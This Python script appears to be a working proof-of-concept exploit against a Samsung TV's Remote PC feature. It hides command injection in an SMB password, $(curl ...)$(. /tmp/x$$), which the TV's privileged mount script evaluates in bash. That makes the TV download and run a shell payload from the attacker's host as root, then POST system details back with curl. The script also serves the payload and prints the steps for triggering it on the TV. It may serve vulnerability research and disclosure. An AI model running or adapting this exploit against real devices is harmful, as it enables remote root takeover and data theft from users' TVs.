#!/usr/bin/env python3
"""Start a disposable RDP + SMB lab and serve a Remote PC/CIFS root payload.

The TV connects to this host through its Remote PC app. When Shared Folder is
clicked, Samsung's privileged mount.smb.sh evaluates the password with bash;
the password fetches this server's /d/<token> script and sources it as uid 0.
"""

from __future__ import annotations

import argparse
import datetime as dt
import http.server
import ipaddress
import os
import re
import secrets
import shutil
import signal
import socket
import subprocess
import sys
import threading
import time
import urllib.parse
from pathlib import Path

HERE = Path(__file__).resolve().parent
ROOT = HERE.parent
HARNESS = ROOT / "harness"
PROOFS = ROOT / "proofs"
IMAGE = "frame-tv-remotepc-lab:bookworm-impacket-0.13.1"
LAB_USER = "frame"
LAB_SHARE = "FRAME"


def detect_host_ip(tv_ip: str) -> str:
    out = subprocess.check_output(["ip", "-4", "route", "get", tv_ip], text=True)
    match = re.search(r"\bsrc\s+(\S+)", out)
    if not match:
        raise SystemExit(f"could not determine local source address for {tv_ip}; pass --host")
    return match.group(1)


def port_open(port: int) -> bool:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.settimeout(0.3)
        return sock.connect_ex(("127.0.0.1", port)) == 0


def wait_ports(ports: tuple[int, ...], timeout: float = 15.0) -> None:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        missing = [port for port in ports if not port_open(port)]
        if not missing:
            return
        time.sleep(0.2)
    raise SystemExit(f"lab services did not open ports: {missing}")


def build_password(host: str, port: int, token: str) -> str:
    """Payload in the character grammar measured on Samsung Remote PC fields."""
    ip = str(ipaddress.IPv4Address(host))
    ifs = "${IFS}"
    target = "/tmp/x$$"
    inner = f"/usr/bin/curl{ifs}http://{ip}:{port}/d/{token}{ifs}>{target}"
    password = f"$({inner})$(.{ifs}{target})"
    if len(password.encode()) > 160:
        raise SystemExit(f"trigger password is {len(password.encode())} bytes, over 160")
    return password


def render_payload(host: str, port: int, token: str) -> bytes:
    callback = f"http://{host}:{port}/proof/{token}"
    return f"""#!/bin/sh
{{
  echo 'REMOTEPC ROOT PROOF'
  /usr/bin/date -u 2>/dev/null || true
  /usr/bin/id
  /usr/bin/uname -a
  /usr/bin/cat /etc/os-release 2>/dev/null || true
}} > /tmp/remotepc-root-proof 2>&1
/usr/bin/curl -fsS -m 8 -X POST --data-binary @/tmp/remotepc-root-proof '{callback}' >/dev/null 2>&1 || true
""".encode()


class Handler(http.server.BaseHTTPRequestHandler):
    payload = b""
    token = ""
    proof_event: threading.Event
    saw_fetch = threading.Event()

    def log_message(self, fmt: str, *args: object) -> None:
        stamp = dt.datetime.now().strftime("%H:%M:%S")
        print(f"[{stamp}] {self.client_address[0]} {fmt % args}", flush=True)

    def _send(self, code: int, body: bytes, content_type: str = "text/plain") -> None:
        self.send_response(code)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self) -> None:  # noqa: N802
        path = urllib.parse.urlparse(self.path).path
        if path == "/health":
            self._send(200, b"ok\n")
        elif path == f"/d/{self.token}":
            self.saw_fetch.set()
            self._send(200, self.payload, "text/x-shellscript")
        else:
            self._send(404, b"not found\n")

    def do_POST(self) -> None:  # noqa: N802
        path = urllib.parse.urlparse(self.path).path
        if path != f"/proof/{self.token}":
            self._send(404, b"not found\n")
            return
        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length)
        PROOFS.mkdir(exist_ok=True)
        stamp = dt.datetime.now().strftime("%Y%m%d-%H%M%S")
        out = PROOFS / f"remotepc-proof-{stamp}.txt"
        out.write_bytes(body)
        print(f"\n=== ROOT PROOF RECEIVED ===\n{body.decode('utf-8', 'replace')}===========================", flush=True)
        print(f"saved: {out}", flush=True)
        self.proof_event.set()
        self._send(200, b"ok\n")


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--tv", default="192.168.1.112", help="TV IPv4 (used only to auto-detect the host IP)")
    parser.add_argument("--host", default=os.environ.get("HOST_IP"), help="host IPv4 the TV can reach")
    parser.add_argument("--port", type=int, default=int(os.environ.get("HTTP_PORT", "8080")))
    parser.add_argument("--no-build", action="store_true", help="skip docker build")
    parser.add_argument("--keep-after-proof", action="store_true", help="keep lab running after proof arrives")
    args = parser.parse_args()

    host = args.host or detect_host_ip(args.tv)
    ipaddress.IPv4Address(host)
    if not 1 <= args.port <= 65535:
        raise SystemExit("--port must be 1..65535")
    if not shutil.which("docker"):
        raise SystemExit("docker is required")

    for port in (3389, 445, args.port):
        if port_open(port):
            raise SystemExit(f"TCP port {port} is already in use on this host")

    token = secrets.token_hex(8)
    password = build_password(host, args.port, token)
    payload = render_payload(host, args.port, token)

    if not args.no_build:
        print("building lab image (first run can take a few minutes)...", flush=True)
        subprocess.run(["docker", "build", "-t", IMAGE, str(HARNESS)], check=True)

    proof_event = threading.Event()
    saw_fetch = threading.Event()
    handler = type(
        "BoundHandler",
        (Handler,),
        {"payload": payload, "token": token, "proof_event": proof_event, "saw_fetch": saw_fetch},
    )
    server = http.server.ThreadingHTTPServer((host, args.port), handler)
    server_thread = threading.Thread(target=server.serve_forever, daemon=True)
    server_thread.start()

    name = f"frame-remotepc-lab-{os.getpid()}"
    container_started = False
    try:
        cmd = [
            "docker", "run", "--rm", "-d", "--name", name, "--network", "host",
            "-e", f"LAB_PASSWORD={password}",
            "-e", f"LAB_USER={LAB_USER}",
            "-e", f"LAB_SHARE={LAB_SHARE}",
            IMAGE,
        ]
        subprocess.run(cmd, check=True, stdout=subprocess.DEVNULL)
        container_started = True
        try:
            wait_ports((3389, 445))
        except SystemExit:
            subprocess.run(["docker", "logs", name], check=False)
            raise

        print("\nRemote PC/CIFS lab is ready\n")
        print(f"  Host PC IP : {host}")
        print(f"  RDP port   : 3389")
        print(f"  SMB share  : {LAB_SHARE}")
        print(f"  Username   : {LAB_USER}")
        print(f"  Password   : {password}")
        print(f"  Password length: {len(password.encode())} bytes")
        print(f"  Payload URL: http://{host}:{args.port}/d/{token}")
        print("\nTV steps:")
        print("  1. Open Remote PC / PC on TV and connect to the Host PC IP above.")
        print(f"  2. Enter username '{LAB_USER}' and the password exactly as printed.")
        print("  3. Enable Shared Folder / remember credentials if shown, then connect.")
        print("  4. In the RDP session reveal the top toolbar and click Shared Folder.")
        print(f"  5. Pick the '{LAB_SHARE}' share.")
        print("\nWaiting for the TV to fetch the payload and POST back the root proof...")
        print("Ctrl-C stops the lab.\n", flush=True)

        while not proof_event.wait(0.5):
            if not container_started or subprocess.run(
                ["docker", "inspect", "-f", "{{.State.Running}}", name],
                capture_output=True, text=True,
            ).stdout.strip() != "true":
                raise SystemExit("lab container exited unexpectedly")

        if not args.keep_after_proof:
            time.sleep(1.0)
            return 0
        print("proof received; keeping lab alive (Ctrl-C to stop)...", flush=True)
        while True:
            time.sleep(1.0)
    except KeyboardInterrupt:
        print("\nstopping...", flush=True)
        return 130
    finally:
        server.shutdown()
        server.server_close()
        if container_started:
            subprocess.run(["docker", "rm", "-f", name], check=False, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        print("lab stopped.", flush=True)


def _handle_sigterm(signum: int, frame: object) -> None:
    raise KeyboardInterrupt


if __name__ == "__main__":
    signal.signal(signal.SIGTERM, _handle_sigterm)
    raise SystemExit(main())
